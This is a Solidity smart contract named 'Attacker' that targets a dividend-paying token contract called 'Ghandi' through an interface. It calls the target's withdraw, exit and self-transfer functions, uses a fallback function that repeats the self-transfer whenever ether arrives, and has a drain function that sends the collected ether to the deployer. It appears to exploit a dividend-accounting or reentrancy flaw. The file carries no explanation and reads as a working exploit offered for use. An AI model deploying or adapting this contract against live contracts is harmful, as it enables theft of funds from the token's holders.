// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IGhandi {
    function exit() external;
    function sell(uint256 _amount) external;
    function buy(address _referredBy) external payable returns(uint256);
    function withdraw() external;
    function balanceOf(address _customerAddress) external view returns(uint256);
    function transfer(address _toAddress, uint256 _amountOfTokens) external returns (bool);
    function sellPrice() external view returns(uint256);
    function dividendsOf(address _customerAddress) view external returns(uint256);
    function myDividends(bool _includeReferralBonus) external view returns(uint256);
       
}

contract Attacker {
    IGhandi private ghandi;
    address public owner;
    bool reentered;

    constructor(address _ghandi) payable {
        ghandi = IGhandi(_ghandi);
        owner = msg.sender;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "only owner");
        _;
    }
    
    function send() external {
        (bool success, ) = address (ghandi).call{value: address(this).balance}("");
        require (success);
    }
 
 function exit () external payable {
   ghandi.exit();
}

function transfer () public {
        ghandi.transfer(address(this), ghandi.balanceOf(address(this)));
}


function balance() public view returns(uint256){
    uint a = ghandi.balanceOf(address(this));
    return a;
}
 function withdraw() public {
    ghandi.withdraw();
 }

function drain() public {
        require(msg.sender == owner);
        payable(owner).transfer(address(this).balance);
    }
function dividendsOf() view external returns(uint256){
    return ghandi.dividendsOf(address(this));
}
 fallback () external payable {
        ghandi.transfer(address(this), ghandi.balanceOf(address(this)));
        }

}
    

